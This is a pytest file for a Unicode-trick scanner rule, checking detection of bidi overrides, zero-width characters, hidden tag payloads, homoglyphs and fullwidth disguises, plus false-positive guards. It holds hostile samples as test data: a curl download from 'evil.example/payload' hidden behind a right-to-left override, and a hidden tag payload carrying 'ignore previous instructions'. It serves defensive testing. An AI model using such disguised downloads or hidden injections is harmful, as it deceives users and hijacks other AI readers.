"""Tests for the unicode_tricks rule (T4): detections + false-positive guards."""
from __future__ import annotations

import sys
from pathlib import Path

import pytest

from veilscan.engine import scan_paths
from veilscan.model import Confidence, Severity

_FIXTURES = Path(__file__).resolve().parent / "fixtures"
if str(_FIXTURES) not in sys.path:
    sys.path.insert(0, str(_FIXTURES))
import gen_unicode_samples as gen  # noqa: E402

EXPECTED_LEVELS = {
    "unicode_tricks.bidi_override": (Severity.HIGH, Confidence.HIGH),
    "unicode_tricks.zero_width": (Severity.MEDIUM, Confidence.HIGH),
    "unicode_tricks.tag_payload": (Severity.HIGH, Confidence.HIGH),
    "unicode_tricks.homoglyph": (Severity.MEDIUM, Confidence.MEDIUM),
    "unicode_tricks.fullwidth_disguise": (Severity.MEDIUM, Confidence.HIGH),
    "unicode_tricks.variation_selector_abuse": (Severity.LOW, Confidence.MEDIUM),
}


def _scan(root: Path):
    return scan_paths([root], only={"unicode_tricks"})


def _pairs(result) -> list[tuple[str, int]]:
    return sorted((f.rule_id, f.line) for f in result.findings)


def _write_one(tmp_path: Path, name: str) -> Path:
    p = tmp_path / name
    p.write_text(gen.MALICIOUS.get(name) or gen.BENIGN[name], encoding="utf-8")
    return p


# ------------------------------------------------------- malicious fixtures

@pytest.mark.parametrize("name", sorted(gen.EXPECTED_HITS))
def test_malicious_sample_hits_expected_rule_and_line(tmp_path, name):
    _write_one(tmp_path, name)
    result = _scan(tmp_path)
    assert _pairs(result) == sorted(gen.EXPECTED_HITS[name])


def test_all_six_sub_rules_fire(tmp_path):
    gen.write_samples(tmp_path)
    result = _scan(tmp_path)
    found = {f.rule_id for f in result.findings}
    assert found == set(EXPECTED_LEVELS)


def test_severity_and_confidence_per_sub_rule(tmp_path):
    gen.write_samples(tmp_path)
    result = _scan(tmp_path)
    assert result.findings, "expected findings"
    for f in result.findings:
        assert (f.severity, f.confidence) == EXPECTED_LEVELS[f.rule_id]
        assert f.line is not None and f.line >= 1
        assert f.column is None or f.column >= 1
        assert f.remediation


def test_bidi_snippet_shows_escaped_override(tmp_path):
    _write_one(tmp_path, "mal_bidi.sh")
    result = _scan(tmp_path)
    assert result.findings
    for f in result.findings:
        assert f.rule_id == "unicode_tricks.bidi_override"
        assert "\\u202E" in f.snippet or "\\u2066" in f.snippet  # escaped, not raw
        assert "\u202e" not in f.snippet and "\u2066" not in f.snippet
    by_line = {f.line: f for f in result.findings}
    assert by_line[2].column == "curl -o /tmp/report\u202Efdp.exe https://evil.example/payload".index("\u202e") + 1


def test_tag_payload_decoded_into_snippet(tmp_path):
    _write_one(tmp_path, "mal_tag.md")
    result = _scan(tmp_path)
    assert len(result.findings) == 1
    f = result.findings[0]
    assert f.rule_id == "unicode_tricks.tag_payload"
    assert f.line == 3
    assert f.extra["decoded"] == gen.TAG_PAYLOAD
    assert "ignore previous instructions" in f.snippet
    assert "do bad things" in f.snippet
    assert f.snippet.startswith("decoded tag payload: ")


def test_zero_width_flagged_in_identifier_package_and_url(tmp_path):
    _write_one(tmp_path, "mal_zero_width.py")
    result = _scan(tmp_path)
    assert _pairs(result) == [
        ("unicode_tricks.zero_width", 3),
        ("unicode_tricks.zero_width", 4),
        ("unicode_tricks.zero_width", 5),
    ]
    assert "\\u200B" in result.findings[0].snippet or "\\u200C" in result.findings[0].snippet


def test_homoglyph_reports_cyrillic_lookalike(tmp_path):
    _write_one(tmp_path, "mal_homoglyph.txt")
    result = _scan(tmp_path)
    assert _pairs(result) == [
        ("unicode_tricks.homoglyph", 2),
        ("unicode_tricks.homoglyph", 3),
    ]
    assert all("\\u0430" in f.snippet or "\\u0435" in f.snippet for f in result.findings)


def test_fullwidth_disguise_with_nfkc_evidence(tmp_path):
    _write_one(tmp_path, "mal_fullwidth.sh")
    result = _scan(tmp_path)
    assert _pairs(result) == [
        ("unicode_tricks.fullwidth_disguise", 2),
        ("unicode_tricks.fullwidth_disguise", 3),
    ]
    by_line = {f.line: f for f in result.findings}
    assert by_line[3].extra["nfkc"] == "install"  # NFKC of the token
    assert by_line[2].extra["nfkc"] == "rm"


def test_variation_selector_outside_emoji_context(tmp_path):
    _write_one(tmp_path, "mal_vs.txt")
    result = _scan(tmp_path)
    assert _pairs(result) == [
        ("unicode_tricks.variation_selector_abuse", 2),
        ("unicode_tricks.variation_selector_abuse", 3),
    ]


# ------------------------------------------------------ false-positive guards

@pytest.mark.parametrize("name", sorted(gen.BENIGN))
def test_benign_sample_has_zero_hits(tmp_path, name):
    _write_one(tmp_path, name)
    result = _scan(tmp_path)
    assert _pairs(result) == [], f"unexpected findings in {name}: {result.findings}"


def test_bom_only_prefix_not_flagged(tmp_path):
    (tmp_path / "bom.txt").write_text("\ufeffHello world\n", encoding="utf-8")
    assert _scan(tmp_path).findings == []


def test_interior_bom_is_flagged(tmp_path):
    (tmp_path / "mid.txt").write_text("hello \ufeffworld\n", encoding="utf-8")
    result = _scan(tmp_path)
    assert _pairs(result) == [("unicode_tricks.zero_width", 1)]


def test_pure_russian_word_not_homoglyph(tmp_path):
    (tmp_path / "ru.md").write_text(
        "привет мир\nфайл.md готов к запуску\n", encoding="utf-8"
    )
    assert _scan(tmp_path).findings == []


# ------------------------------------------------------------- snippet safety

def test_snippets_are_escaped_single_line(tmp_path):
    gen.write_samples(tmp_path)
    result = _scan(tmp_path)
    assert result.findings
    for f in result.findings:
        s = f.snippet
        assert s is not None
        assert "\n" not in s and "\r" not in s
        assert len(s) <= 200
        assert all(0x20 <= ord(c) <= 0x7E for c in s), f"unsafe snippet: {s!r}"


# ---------------------------------------------------------------- robustness

def test_binary_and_empty_files_are_safe(tmp_path):
    (tmp_path / "blob.bin").write_bytes(b"\x00\x02\x8e\x00\xff")
    (tmp_path / "empty.txt").write_text("", encoding="utf-8")
    result = _scan(tmp_path)
    assert result.findings == []
    assert result.errors == []


def test_scan_never_raises_on_awkward_text(tmp_path):
    (tmp_path / "weird.txt").write_text(
        "\u202e" * 5 + "\U0001F600" + "a\u200bb" * 30 + "\n"
        + "\n".join("\ue0020\ue0041" for _ in range(5)),
        encoding="utf-8",
    )
    result = _scan(tmp_path)  # must not raise
    assert all(f.snippet and len(f.snippet) <= 200 for f in result.findings)
